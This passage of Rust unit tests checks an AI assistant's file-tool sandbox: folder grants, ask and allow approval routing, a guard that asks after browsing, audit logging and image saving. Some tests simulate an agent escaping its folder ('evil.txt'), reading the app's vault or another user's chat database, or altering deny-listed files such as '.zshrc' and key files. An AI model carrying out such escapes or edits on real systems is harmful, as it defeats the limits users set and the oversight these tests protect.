        // leave a propose/rejected trace (paths only, never contents).
        let (folder, _guard) = tempdir();
        let (outside, _guard2) = tempdir();
        let (dir, _guard3) = granted_dir(&folder);
        let st = state();
        let err = propose(
            &dir,
            &st,
            "nan",
            None,
            &ToolAction::WriteFile {
                path: canon(&outside).join("evil.txt").display().to_string(),
                content: "x".into(),
            },
        )
        .expect_err("escape");
        assert_eq!(err.kind, "escape");
        let entries = audit::tail(&dir, 10).expect("tail");
        let last = entries.last().expect("rejection must be audited");
        assert_eq!(last.event, "propose");
        assert_eq!(last.outcome, "rejected");
        assert_eq!(last.action, "write_file");
        assert!(
            last.detail
                .as_deref()
                .unwrap_or("")
                .contains("outside every folder"),
            "detail carries the path summary"
        );
    }

    #[test]
    fn propose_audits_unknown_profile() {
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let err = propose(
            &dir,
            &st,
            "bogus",
            None,
            &ToolAction::ReadFile {
                path: "/tmp/x".into(),
            },
        )
        .expect_err("protocol");
        assert_eq!(err.kind, "protocol");
        let entries = audit::tail(&dir, 10).expect("tail");
        let last = entries.last().expect("rejection must be audited");
        assert_eq!(last.event, "propose");
        assert_eq!(last.outcome, "rejected");
        assert_eq!(last.profile_id.as_deref(), Some("bogus"));
    }

    // ------------------------------ native confirmation (every action) --

    #[test]
    fn every_action_kind_has_a_plain_confirmation_naming_its_target() {
        let cases = [
            ToolAction::ReadFile {
                path: "/u/doc.txt".into(),
            },
            ToolAction::ListFiles {
                path: "/u/doc.txt".into(),
            },
            ToolAction::WriteFile {
                path: "/u/doc.txt".into(),
                content: "SECRET-CONTENT".into(),
            },
            ToolAction::ReplaceFile {
                path: "/u/doc.txt".into(),
                old: "SECRET-CONTENT".into(),
                new: "y".into(),
            },
            ToolAction::RunCommand {
                cmd: "ls -la".into(),
                cwd_in_grant: "/u/doc.txt".into(),
            },
        ];
        for action in &cases {
            let (title, text) = confirmation_text(action, "+1 −0 lines", None);
            assert!(!title.is_empty());
            assert!(text.contains("/u/doc.txt"), "target shown: {text}");
            assert!(text.contains("¿Se lo permites?"));
            // Without a diff, no content is ever echoed into the dialog.
            assert!(!text.contains("SECRET-CONTENT"));
        }
        let (_, run) = confirmation_text(&cases[4], "", None);
        assert!(run.contains("ls -la"), "the exact command is shown");
    }

    #[test]
    fn write_confirmations_preview_a_bounded_change() {
        let diff = std::iter::once("--- a\n+++ b\n@@ -1 +1 @@".to_string())
            .chain((0..40).map(|i| format!("+line {i}")))
            .collect::<Vec<_>>()
            .join("\n");
        let action = ToolAction::WriteFile {
            path: "/u/a.md".into(),
            content: String::new(),
        };
        let (_, text) = confirmation_text(&action, "", Some(&diff));
        assert!(text.contains("Cambios:"));
        assert!(text.contains("+line 0"));
        assert!(!text.contains("+line 39"), "preview is bounded");
        assert!(!text.contains("+++ b"), "file headers are not shown");
        assert!(text.ends_with('…'));
    }

    // ------------------------------------------ computer-wide mode --

    /// App data INSIDE the stand-in $HOME (like macOS), with a computer-wide
    /// grant rooted at that $HOME saved into the app data dir.
    fn computer_wide_layout() -> (PathBuf, PathBuf, tempfile::TempDir) {
        let tmp = tempfile::tempdir().expect("tempdir");
        let home = canon(tmp.path()).join("home");
        let app_data = home.join("Library").join("app-data");
        fs::create_dir_all(&app_data).expect("app data");
        let mut store = grants::default_store();
        store.add_computer_wide_grant(
            "cw".into(),
            "nan",
            home.clone(),
            "t".into(),
            ApprovalMode::Ask,
        );
        grants::save(&app_data, &store).expect("save");
        (home, app_data, tmp)
    }

    #[test]
    fn a_realm_switch_resets_scopes_proposals_and_the_temp_namespace() {
        let st = state();
        st.set_conversation_scope(1, Some(vec!["g-of-a".into()]));
        let before = st.scratch_dir(1);
        st.reset_for_realm_switch();
        assert_eq!(st.conversation_scope(Some(1)), None);
        let after = st.scratch_dir(1);
        assert_ne!(
            before, after,
            "conversation 1 of the next user is another folder"
        );
        assert!(after.ends_with("conversation-1"));
    }

    #[test]
    fn a_realm_tools_store_still_protects_the_whole_app_data_root() {
        // Privacy fix: the tools store moved into the user's realm folder;
        // the sandbox must keep refusing the vault, profiles.json and EVERY
        // realm (another user's chat.db above all), not just its own.
        let (home, app_data, _guard) = computer_wide_layout();
        let realm = crate::realm::realm_dir(&app_data, &crate::realm::realm_hash("nan:a"));
        let other = crate::realm::realm_dir(&app_data, &crate::realm::realm_hash("nan:b"));
        fs::create_dir_all(&other).expect("other realm");
        grants::save(&realm, &grants::load_or_seed(&app_data).expect("load")).expect("save");
        fs::write(app_data.join("vault.bin"), "x").expect("vault");
        fs::write(app_data.join("profiles.json"), "{}").expect("profiles");
        fs::write(other.join("chat.db"), "B").expect("other db");
        fs::write(home.join("notes.txt"), "hola").expect("home file");
        let st = state();
        for target in [
            app_data.join("vault.bin"),
            app_data.join("profiles.json"),
            other.join("chat.db"),
            realm.join(grants::STORE_FILE),
        ] {
            let err = propose(
                &realm,
                &st,
                "nan",
                None,
                &ToolAction::ReadFile {
                    path: target.display().to_string(),
                },
            )
            .expect_err("app data root is protected");
            assert_eq!(err.kind, "scope", "{}", target.display());
        }
        propose(
            &realm,
            &st,
            "nan",
            None,
            &ToolAction::ReadFile {
                path: home.join("notes.txt").display().to_string(),
            },
        )
        .expect("the realm's own computer-wide grant still works");
    }

    #[test]
    fn computer_wide_grant_reaches_home_but_never_the_app_data() {
        let (home, app_data, _guard) = computer_wide_layout();
        fs::write(home.join("notes.txt"), "hola").expect("write");
        let st = state();
        // Anywhere under $HOME is proposable…
        let proposal = propose(
            &app_data,
            &st,
            "nan",
            None,
            &ToolAction::ReadFile {
                path: home.join("notes.txt").display().to_string(),
            },
        )
        .expect("home file is in scope");
        let outcome = execute(&app_data, &st, &proposal.id).expect("executes");
        assert_eq!(outcome.content.as_deref(), Some("hola"));
        // …but the app's own data (tool policy, audit log, chat DB) is not.
        for target in [app_data.join("tools.json"), app_data.clone()] {
            let err = propose(
                &app_data,
                &st,
                "nan",
                None,
                &ToolAction::ReadFile {
                    path: target.display().to_string(),
                },
            )
            .expect_err("app data is protected");
            assert_eq!(err.kind, "scope");
        }
        let err = propose(
            &app_data,
            &st,
            "nan",
            None,
            &ToolAction::WriteFile {
                path: app_data.join("tools.json").display().to_string(),
                content: "{}".into(),
            },
        )
        .expect_err("policy rewrite refused");
        assert_eq!(err.kind, "scope");
    }

    #[test]
    fn workspace_reports_roots_and_modes_per_profile() {
        let (home, _app_data, _guard) = computer_wide_layout();
        let mut store = grants::default_store();
        assert_eq!(workspace_from_store(&store, "nan"), None);
        store.add_computer_wide_grant(
            "cw".into(),
            "nan",
            home.clone(),
            "t".into(),
            ApprovalMode::Ask,
        );
        store.set_run_command_enabled(true);
        let ws = workspace_from_store(&store, "nan").expect("workspace");
        assert_eq!(ws.roots, vec![home]);
        assert!(ws.computer_wide);
        assert!(ws.run_command);
        assert_eq!(workspace_from_store(&store, "helmcode"), None);
    }

    // ------------------------------------- S13/S14 approval routing --

    use std::sync::atomic::{AtomicUsize, Ordering};

    /// Records every prompt; answers all of them with `answer`.
    struct FakeApprover {
        answer: bool,
        native_calls: AtomicUsize,
        /// (title, text) of every native dialog shown.
        native_texts: Mutex<Vec<(String, String)>>,
        inline_calls: Mutex<Vec<ApprovalRequest>>,
    }

    impl FakeApprover {
        fn answering(answer: bool) -> Self {
            FakeApprover {
                answer,
                native_calls: AtomicUsize::new(0),
                native_texts: Mutex::new(Vec::new()),
                inline_calls: Mutex::new(Vec::new()),
            }
        }
        fn prompts(&self) -> (usize, usize) {
            (
                self.native_calls.load(Ordering::SeqCst),
                self.inline_calls.lock().expect("lock").len(),
            )
        }
    }

    impl Approver for FakeApprover {
        fn native(&self, title: String, text: String) -> impl Future<Output = bool> + Send {
            self.native_calls.fetch_add(1, Ordering::SeqCst);
            self.native_texts.lock().expect("lock").push((title, text));
            let answer = self.answer;
            async move { answer }
        }
        fn inline(&self, request: ApprovalRequest) -> impl Future<Output = bool> + Send {
            self.inline_calls.lock().expect("lock").push(request);
            let answer = self.answer;
            async move { answer }
        }
    }

    /// propose → approve (by route) → execute, like `run_model_action`.
    fn run_with(
        dir: &Path,
        st: &ToolsState,
        approver: &FakeApprover,
        action: &ToolAction,
    ) -> Result<(ApprovalRoute, ToolOutcome), Rejection> {
        let proposal = propose(dir, st, "nan", Some(1), action)?;
        let route = tauri::async_runtime::block_on(approve_proposal(dir, st, approver, &proposal))?;
        let outcome = execute(dir, st, &proposal.id)?;
        Ok((route, outcome))
    }

    fn set_grant_mode(dir: &Path, grant_id: &str, mode: ApprovalMode) {
        let mut store = grants::load_or_seed(dir).expect("load");
        store.set_mode(grant_id, mode).expect("set mode");
        grants::save(dir, &store).expect("save");
    }

    fn path_str(path: &Path) -> String {
        path.display().to_string()
    }

    #[test]
    fn the_browsing_guard_routes_only_commands_and_changes_and_only_when_on() {
        use ApprovalRoute::*;
        for kind in [
            "run_command",
            "write_file",
            "replace_file",
            "move_path",
            "delete_path",
            "save_image",
            "write_website",
        ] {
            assert_eq!(
                route_after_browsing(Auto, kind, true, true, false),
                Inline,
                "{kind}"
            );
            assert_eq!(
                route_after_browsing(Auto, kind, true, false, false),
                Auto,
                "{kind}: guard off"
            );
            assert_eq!(
                route_after_browsing(Auto, kind, false, true, false),
                Auto,
                "{kind}: not browsed"
            );
        }
        for kind in ["read_file", "list_files"] {
            assert_eq!(
                route_after_browsing(Auto, kind, true, true, false),
                Auto,
                "{kind} stays free"
            );
        }
        // Asking routes are never relaxed.
        assert_eq!(
            route_after_browsing(Native, "run_command", true, false, false),
            Native
        );
        assert_eq!(
            route_after_browsing(Inline, "write_file", false, false, false),
            Inline
        );
    }

    #[test]
    fn after_browsing_allow_mode_asks_for_changes_until_the_next_message() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        browser_asks(&dir);
        let write = ToolAction::WriteFile {
            path: path_str(&root.join("a.txt")),
            content: "uno".into(),
        };
        let read = ToolAction::ReadFile {
            path: path_str(&root.join("a.txt")),
        };
        // The assistant browsed in conversation 1 (run_with uses it).
        st.mark_browsed(1);
        assert!(st.browsed(Some(1)) && !st.browsed(Some(2)) && !st.browsed(None));
        let approver = FakeApprover::answering(true);
        let (route, _) = run_with(&dir, &st, &approver, &write).expect("asked, then allowed");
        assert_eq!(route, ApprovalRoute::Inline);
        assert_eq!(approver.prompts(), (0, 1));
        let request = approver.inline_calls.lock().unwrap()[0].clone();
        assert!(request.after_browsing, "the card says why it asks");
        // Reads stay free.
        let (route, _) = run_with(&dir, &st, &approver, &read).expect("read");
        assert_eq!(route, ApprovalRoute::Auto);
        // A decline executes nothing.
        let deny = FakeApprover::answering(false);
        assert!(run_with(&dir, &st, &deny, &write).is_err());
        // The user's next message ends the guard.
        st.clear_browsed(1);
        let silent = FakeApprover::answering(false);
        let (route, _) = run_with(&dir, &st, &silent, &write).expect("allow mode again");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(silent.prompts(), (0, 0));
    }

    #[test]
    fn with_the_browser_mode_on_allow_allow_mode_runs_without_asking_after_browsing() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        assert_eq!(
            grants::load_or_seed(&dir).unwrap().browser_mode,
            ApprovalMode::Allow,
            "allow by default since 0.2.16"
        );
        browser_asks(&dir);
        apply_browser_mode(&dir, &st, ApprovalMode::Allow).expect("stored");
        st.mark_browsed(1);
        let approver = FakeApprover::answering(false);
        let write = ToolAction::WriteFile {
            path: path_str(&root.join("a.txt")),
            content: "uno".into(),
        };
        let (route, _) = run_with(&dir, &st, &approver, &write).expect("no prompt");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(approver.prompts(), (0, 0));
        // The change is audited.
        assert!(
            audit::tail(&dir, 50)
                .expect("audit")
                .iter()
                .any(|e| { e.action == "browser_mode" && e.detail.as_deref() == Some("allow") })
        );
        // Back to ask: the guard asks again.
        apply_browser_mode(&dir, &st, ApprovalMode::Ask).expect("stored");
        let asked = FakeApprover::answering(true);
        let (route, _) = run_with(&dir, &st, &asked, &write).expect("asked");
        assert_eq!(route, ApprovalRoute::Inline);
        // A realm switch forgets every browsed conversation.
        st.reset_for_realm_switch();
        assert!(!st.browsed(Some(1)));
    }

    #[test]
    fn a_session_allow_lifts_the_guard_until_ask_or_a_realm_switch() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        browser_asks(&dir);
        let write = ToolAction::WriteFile {
            path: path_str(&root.join("a.txt")),
            content: "uno".into(),
        };
        assert!(!st.browser_session_allowed(), "off at start");
        apply_browser_session_allow(&dir, &st).expect("session allow");
        assert!(st.browser_session_allowed());
        // Never persisted.
        assert_eq!(
            grants::load_or_seed(&dir).unwrap().browser_mode,
            ApprovalMode::Ask
        );
        st.mark_browsed(1);
        let silent = FakeApprover::answering(false);
        let (route, _) = run_with(&dir, &st, &silent, &write).expect("no prompt");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(silent.prompts(), (0, 0));
        // A realm switch ends it: the next user decides for themselves.
        st.reset_for_realm_switch();
        assert!(!st.browser_session_allowed());
        st.mark_browsed(1);
        let asked = FakeApprover::answering(true);
        let (route, _) = run_with(&dir, &st, &asked, &write).expect("asked");
        assert_eq!(route, ApprovalRoute::Inline);
        // Choosing "ask" also ends a session allow.
        apply_browser_session_allow(&dir, &st).expect("session allow");
        apply_browser_mode(&dir, &st, ApprovalMode::Ask).expect("ask");
        assert!(!st.browser_session_allowed());
    }

    #[test]
    fn the_browser_permission_is_the_stored_mode_or_the_session_allow() {
        assert!(!browser_allows(ApprovalMode::Ask, false));
        assert!(browser_allows(ApprovalMode::Ask, true));
        assert!(browser_allows(ApprovalMode::Allow, false));
        assert!(browser_allows(ApprovalMode::Allow, true));
    }

    #[test]
    fn the_allow_dialogs_name_what_keeps_asking() {
        for session in [false, true] {
            let (title, text, accept) = browser_allow_dialog(session);
            assert!(text.contains("Entrar en cuentas, pagar"));
            assert!(text.contains("red local"));
            // And what stops asking: in the user's own Chrome that means
            // their real accounts.
            assert!(text.contains("enviar, publicar o borrar"));
            assert!(!title.is_empty() && !accept.is_empty());
            assert_eq!(text.contains("hasta que cierres"), session);
        }
    }

    #[test]
    fn the_browser_backend_parses_only_its_two_values() {
        use grants::BrowserBackendKind::{Extension, InApp};
        assert_eq!(parse_browser_backend("in_app"), Ok(InApp));
        assert_eq!(parse_browser_backend("extension"), Ok(Extension));
        for bad in ["", "chrome", "Extension", "in-app"] {
            assert!(parse_browser_backend(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn choosing_the_browser_backend_is_stored_and_audited_per_account() {
        use grants::BrowserBackendKind::{Extension, InApp};
        let (folder, _guard) = tempdir();
        let (dir, _guard2) = granted_dir(&folder);
        assert_eq!(grants::load_or_seed(&dir).unwrap().browser_backend, InApp);
        apply_browser_backend(&dir, Extension).expect("stored");
        let store = grants::load_or_seed(&dir).unwrap();
        assert_eq!(store.browser_backend, Extension);
        // Nothing else of the store changes (grants, browser mode).
        assert_eq!(store.grants.len(), 1);
        apply_browser_backend(&dir, InApp).expect("stored");
        assert_eq!(grants::load_or_seed(&dir).unwrap().browser_backend, InApp);
        let audited: Vec<_> = audit::tail(&dir, 50)
            .expect("audit")
            .into_iter()
            .filter(|e| e.event == "settings" && e.action == "browser_backend")
            .filter_map(|e| e.detail)
            .collect();
        assert_eq!(audited, ["extension", "in_app"]);
    }

    #[test]
    fn the_extension_dialog_never_gives_devtools_advice() {
        let (_, text, _) = browser_backend_dialog();
        // Never the DevTools advice (spike NOTES §6: it does not block).
        assert!(!text.contains("DevTools"));
        // Says what "Preguntar siempre" still guards in the user's accounts.
        assert!(text.contains("antes de enviar, publicar o borrar"));
    }

    #[test]
    fn allow_mode_runs_every_covered_action_without_a_prompt() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        // An approver that would DENY everything: allow mode must never ask.
        let approver = FakeApprover::answering(false);
        let actions = [
            ToolAction::WriteFile {
                path: path_str(&root.join("a.txt")),
                content: "uno".into(),
            },
            ToolAction::ReadFile {
                path: path_str(&root.join("a.txt")),
            },
            ToolAction::ListFiles {
                path: path_str(&root),
            },
            ToolAction::ReplaceFile {
                path: path_str(&root.join("a.txt")),
                old: "uno".into(),
                new: "dos".into(),
            },
            ToolAction::MovePath {
                from: path_str(&root.join("a.txt")),
                to: path_str(&root.join("b.txt")),
                overwrite: false,
            },
            ToolAction::DeletePath {
                path: path_str(&root.join("b.txt")),
            },
        ];
        for action in &actions {
            let (route, _) = run_with(&dir, &st, &approver, action)
                .unwrap_or_else(|err| panic!("{} failed: {err:?}", action.kind()));
            assert_eq!(
                route,
                ApprovalRoute::Auto,
                "{} must not prompt",
                action.kind()
            );
        }
        assert_eq!(approver.prompts(), (0, 0), "no prompt of any kind");
        assert!(!root.join("a.txt").exists() && !root.join("b.txt").exists());
        // The auto approvals are audited as such.
        let auto = audit::tail(&dir, 200)
            .expect("audit")
            .into_iter()
            .filter(|e| {
                e.event == "approve"
                    && e.detail
                        .as_deref()
                        .is_some_and(|d| d.contains("allow mode"))
            })
            .count();
        assert_eq!(auto, actions.len());
    }

    #[test]
    fn ask_mode_prompts_inline_and_a_deny_executes_nothing() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        let st = state();
        let approver = FakeApprover::answering(false);
        let target = root.join("nuevo.txt");
        let proposal = propose(
            &dir,
            &st,
            "nan",
            Some(7),
            &ToolAction::WriteFile {
                path: path_str(&target),
                content: "hola".into(),
            },
        )
        .expect("propose");
        let err = tauri::async_runtime::block_on(approve_proposal(&dir, &st, &approver, &proposal))
            .expect_err("declined");
        assert_eq!(err.kind, "declined");
        assert_eq!(
            approver.prompts(),
            (0, 1),
            "one inline card, no native dialog"
        );
        let request = approver.inline_calls.lock().expect("lock")[0].clone();
        assert_eq!(request.action, "write_file");
        assert_eq!(request.conversation_id, Some(7));
        assert_eq!(request.path.as_deref(), Some(path_str(&target).as_str()));
        assert!(
            request.diff_preview.is_some(),
            "the card previews the change"
        );
        // The declined proposal is gone: it can never be executed later.
        assert_eq!(
            execute(&dir, &st, &proposal.id).expect_err("consumed").kind,
            "unknown_proposal"
        );
        assert!(!target.exists());

        // Granting in ask mode executes, still through the inline card.
        let approver = FakeApprover::answering(true);
        let (route, _) = run_with(
            &dir,
            &st,
            &approver,
            &ToolAction::WriteFile {
                path: path_str(&target),
                content: "hola".into(),
            },
        )
        .expect("granted");
        assert_eq!(route, ApprovalRoute::Inline);
        assert_eq!(fs::read_to_string(&target).expect("written"), "hola");
    }

    #[test]
    fn computer_wide_in_ask_mode_uses_the_native_dialog() {
        let (home, app_data, _guard) = computer_wide_layout();
        fs::write(home.join("notes.txt"), "hola").expect("write");
        let st = state();
        let approver = FakeApprover::answering(true);
        let (route, outcome) = run_with(
            &app_data,
            &st,
            &approver,
            &ToolAction::ReadFile {
                path: path_str(&home.join("notes.txt")),
            },
        )
        .expect("read");
        assert_eq!(route, ApprovalRoute::Native);
        assert_eq!(approver.prompts(), (1, 0));
        assert_eq!(outcome.content.as_deref(), Some("hola"));
    }

    // ------------------------------- R22 whole-computer allow mode --

    /// Whole computer in `allow` plus a `Strict` folder in `ask` and an
    /// `Open` folder in `allow`, all under `$HOME`.
    fn mixed_computer_wide_layout() -> (PathBuf, PathBuf, tempfile::TempDir) {
        let (home, app_data, guard) = computer_wide_layout();
        let mut store = grants::load_or_seed(&app_data).expect("load");
        for (id, name) in [("strict", "Strict"), ("open", "Open")] {
            fs::create_dir_all(home.join(name)).expect("mkdir");
            fs::write(home.join(name).join("a.txt"), "hola").expect("write");
            store
                .add_grant(id.into(), "nan", home.join(name), "t".into())
                .expect("add");
        }
        store
            .set_mode("open", ApprovalMode::Allow)
            .expect("open allow");
        store.set_mode("cw", ApprovalMode::Allow).expect("cw allow");
        grants::save(&app_data, &store).expect("save");
        fs::write(home.join("notes.txt"), "hola").expect("write");
        (home, app_data, guard)
    }

    fn read(path: &Path) -> ToolAction {
        ToolAction::ReadFile {
            path: path_str(path),
        }
    }

    #[test]
    fn after_browsing_a_computer_wide_allow_asks_through_the_native_dialog() {
        assert_eq!(
            route_after_browsing(ApprovalRoute::Auto, "write_file", true, true, true),
            ApprovalRoute::Native
        );
        assert_eq!(
            route_after_browsing(ApprovalRoute::Auto, "read_file", true, true, true),
            ApprovalRoute::Auto
        );
        let (home, app_data, _guard) = mixed_computer_wide_layout();
        let st = state();
        browser_asks(&app_data);
        st.mark_browsed(1);
        let approver = FakeApprover::answering(true);
        let (route, _) = run_with(
            &app_data,
            &st,
            &approver,
            &ToolAction::WriteFile {
                path: path_str(&home.join("new.txt")),
                content: "x".into(),
            },
        )
        .expect("asked natively, allowed");
        assert_eq!(route, ApprovalRoute::Native);
        assert_eq!(approver.prompts(), (1, 0));
        assert!(AFTER_BROWSING_NOTE.starts_with("Se pregunta porque"));
        let (_, text) = approver.native_texts.lock().unwrap()[0].clone();
        assert!(text.ends_with(AFTER_BROWSING_NOTE), "{text}");
    }

    #[test]
    fn computer_wide_allow_runs_without_a_prompt_outside_asking_folders() {
        let (home, app_data, _guard) = mixed_computer_wide_layout();
        let st = state();
        // An approver that would DENY everything: allow must never ask.
        let approver = FakeApprover::answering(false);
        let (route, outcome) =
            run_with(&app_data, &st, &approver, &read(&home.join("notes.txt"))).expect("read");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(outcome.content.as_deref(), Some("hola"));
        let (route, _) =
            run_with(&app_data, &st, &approver, &read(&home.join("Open/a.txt"))).expect("open");
        assert_eq!(
            route,
            ApprovalRoute::Auto,
            "a folder in allow keeps allowing"
        );
        // A write anywhere else in $HOME also runs without a prompt.
        let (route, _) = run_with(
            &app_data,
            &st,
            &approver,
            &ToolAction::WriteFile {
                path: path_str(&home.join("new.txt")),
                content: "x".into(),
            },
        )
        .expect("write");
        assert_eq!(route, ApprovalRoute::Auto);
        assert_eq!(approver.prompts(), (0, 0));
    }

    #[test]
    fn a_folder_that_asks_keeps_asking_under_computer_wide_allow() {
        let (home, app_data, _guard) = mixed_computer_wide_layout();
        let strict_file = home.join("Strict/a.txt");

        // Folder selected in the conversation: its own inline card.
        let st = state();
        let approver = FakeApprover::answering(true);
        let (route, _) = run_with(&app_data, &st, &approver, &read(&strict_file)).expect("read");
        assert_eq!(route, ApprovalRoute::Inline);
        assert_eq!(approver.prompts(), (0, 1));

        // Folder NOT selected: reached through the computer-wide grant, it
        // still asks (natively, as the whole computer does).
        let st = state();
        st.set_conversation_scope(1, Some(Vec::new()));
        let approver = FakeApprover::answering(true);
        let (route, _) = run_with(&app_data, &st, &approver, &read(&strict_file)).expect("read");
        assert_eq!(route, ApprovalRoute::Native);
        assert_eq!(approver.prompts(), (1, 0));

        // Declined: nothing runs.
        let approver = FakeApprover::answering(false);
        let err = run_with(&app_data, &st, &approver, &read(&strict_file)).expect_err("declined");
        assert_eq!(err.kind, "declined");

        // A move from the open part of $HOME INTO the asking folder asks.
        let proposal = propose(
            &app_data,
            &st,
            "nan",
            Some(1),
            &ToolAction::MovePath {
                from: path_str(&home.join("notes.txt")),
                to: path_str(&home.join("Strict/notes.txt")),
                overwrite: false,
            },
        )
        .expect("propose");
        let store = grants::load_or_seed(&app_data).expect("load");
        assert_eq!(approval_route(&store, &proposal), ApprovalRoute::Native);
    }

    #[test]
    fn computer_wide_allow_never_unlocks_the_app_data_or_the_deny_list() {
        let (home, app_data, _guard) = mixed_computer_wide_layout();
        let st = state();
        let approver = FakeApprover::answering(true);
        let err = run_with(
            &app_data,
            &st,
            &approver,
            &read(&app_data.join(grants::STORE_FILE)),
        )
        .expect_err("app data");
        assert_eq!(err.kind, "scope");
        let err = run_with(
            &app_data,
            &st,
            &approver,
            &ToolAction::WriteFile {
                path: path_str(&home.join(".zshrc")),
                content: "x".into(),
            },
        )
        .expect_err("deny-list");
        assert_ne!(err.kind, "declined");
        assert!(!home.join(".zshrc").exists());
        assert_eq!(approver.prompts(), (0, 0));
    }

    #[test]
    fn allow_mode_never_unlocks_the_deny_list_or_protected_targets() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::write(root.join(".zshrc"), "export X=1").expect("zshrc");
        fs::write(root.join("server.pem"), "key").expect("pem");
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let st = state();
        let approver = FakeApprover::answering(true);
        for action in [
            ToolAction::WriteFile {
                path: path_str(&root.join("id.key")),
                content: "x".into(),
            },
            ToolAction::DeletePath {
                path: path_str(&root.join(".zshrc")),
            },
            ToolAction::MovePath {
                from: path_str(&root.join("server.pem")),
                to: path_str(&root.join("server.txt")),
                overwrite: false,
            },
            ToolAction::MovePath {
                from: path_str(&root.join("server.pem")),
                to: path_str(&root.join(".bashrc")),
                overwrite: false,
            },
            ToolAction::DeletePath {
                path: path_str(&root),
            },
        ] {
            let err = run_with(&dir, &st, &approver, &action).expect_err("refused");
            assert_eq!(err.kind, "scope", "{}: {err:?}", action.kind());
        }
        assert_eq!(approver.prompts(), (0, 0), "refused before any prompt");
        assert!(root.join(".zshrc").exists() && root.join("server.pem").exists());
        assert!(!root.join("id.key").exists());
    }

    // ------------------------ round 6: generate_image save_path --

    const FAKE_PNG: &[u8] = b"\x89PNG\r\n\x1a\nround6";

    /// A file exactly where the image tool saves: `<app data>/images/<uuid>.png`.
    fn generated_image(dir: &Path) -> PathBuf {
        let images = crate::images::images_dir(dir);
        fs::create_dir_all(&images).expect("images dir");
        let path = images.join(format!("{}.png", uuid::Uuid::new_v4()));
        fs::write(&path, FAKE_PNG).expect("png");
        canon(&path)
    }

    /// A state whose session temp folders live in a test tempdir.
    fn state_with_scratch(base: &Path) -> ToolsState {
        let mut st = state();
        st.scratch_base = base.to_path_buf();
        st
    }

    fn save_image(
        dir: &Path,
        st: &ToolsState,
        approver: &FakeApprover,
        source: &Path,
        save_path: &str,
    ) -> ImageSave {
        tauri::async_runtime::block_on(save_generated_image(
            dir, st, approver, "nan", 1, source, save_path,
        ))
    }

    #[test]
    fn save_image_inside_an_allow_grant_copies_without_a_prompt() {
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        fs::create_dir_all(root.join("art")).expect("art");
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let source = generated_image(&dir);
        // An approver that would deny: allow mode must never ask.
        let approver = FakeApprover::answering(false);
        let dest = root.join("art").join("zorro.png");
        let save = save_image(&dir, &st, &approver, &source, &path_str(&dest));
        let ImageSave::Saved(outcome) = &save else {
            panic!("expected Saved, got {save:?}");
        };
        assert_eq!(outcome.produced, vec![path_str(&dest)]);
        assert_eq!(save.saved_path(), Some(path_str(&dest).as_str()));
        assert_eq!(fs::read(&dest).expect("saved"), FAKE_PNG);
        assert!(source.exists(), "the chat keeps its inline copy");
        assert_eq!(approver.prompts(), (0, 0));
        let report = image_save_for_model(&save);
        assert_eq!(report["saved"], true);
        assert_eq!(report["saved_to"], path_str(&dest));
        // A folder save_path keeps the generated file name; an extension-less
        // name gets `.png`.
        let save = save_image(&dir, &st, &approver, &source, &path_str(&root));
        let into_folder = root.join(source.file_name().expect("name"));
        assert_eq!(save.saved_path(), Some(path_str(&into_folder).as_str()));
        let save = save_image(&dir, &st, &approver, &source, &path_str(&root.join("logo")));
        assert_eq!(
            save.saved_path(),
            Some(path_str(&root.join("logo.png")).as_str())
        );
    }

    #[test]
    fn save_image_keeps_the_generated_images_own_format() {
        // A JPEG reply: the image is saved as `<uuid>.jpg`, and the
        // copy (bytes as they are) must never be named `.png`.
        const FAKE_JPEG: &[u8] = b"\xFF\xD8\xFF\xE0round6";
        let (folder, _guard) = tempdir();
        let root = canon(&folder);
        let (dir, _guard2) = granted_dir(&folder);
        set_grant_mode(&dir, "g1", ApprovalMode::Allow);
        let (scratch, _guard3) = tempdir();
        let st = state_with_scratch(&scratch);
        let images = crate::images::images_dir(&dir);
        fs::create_dir_all(&images).expect("images dir");
        let source = images.join(format!("{}.jpg", uuid::Uuid::new_v4()));
        fs::write(&source, FAKE_JPEG).expect("jpg");
        let source = canon(&source);
        let approver = FakeApprover::answering(false);
        for (asked, saved) in [
            ("zorro.png", "zorro.jpg"),
            ("zorro.jpeg", "zorro.jpeg"),
            ("zorro.jpg", "zorro.jpg"),
            ("zorro", "zorro.jpg"),
        ] {
            let save = save_image(&dir, &st, &approver, &source, &path_str(&root.join(asked)));
            assert_eq!(
                save.saved_path(),
                Some(path_str(&root.join(saved)).as_str()),
                "{asked}"
            );
            assert_eq!(fs::read(root.join(saved)).expect("saved"), FAKE_JPEG);
        }
        // A folder keeps the generated `<uuid>.jpg` name.
        let save = save_image(&dir, &st, &approver, &source, &path_str(&root));
        let into_folder = root.join(source.file_name().expect("name"));
        assert_eq!(save.saved_path(), Some(path_str(&into_folder).as_str()));
        // And a PNG asked as `.jpg` is saved as `.png`.
        let png = generated_image(&dir);
        let save = save_image(
            &dir,
            &st,
            &approver,
            &png,
            &path_str(&root.join("logo.jpg")),
        );
        assert_eq!(
            save.saved_path(),
            Some(path_str(&root.join("logo.png")).as_str())
        );
    }

    #[test]
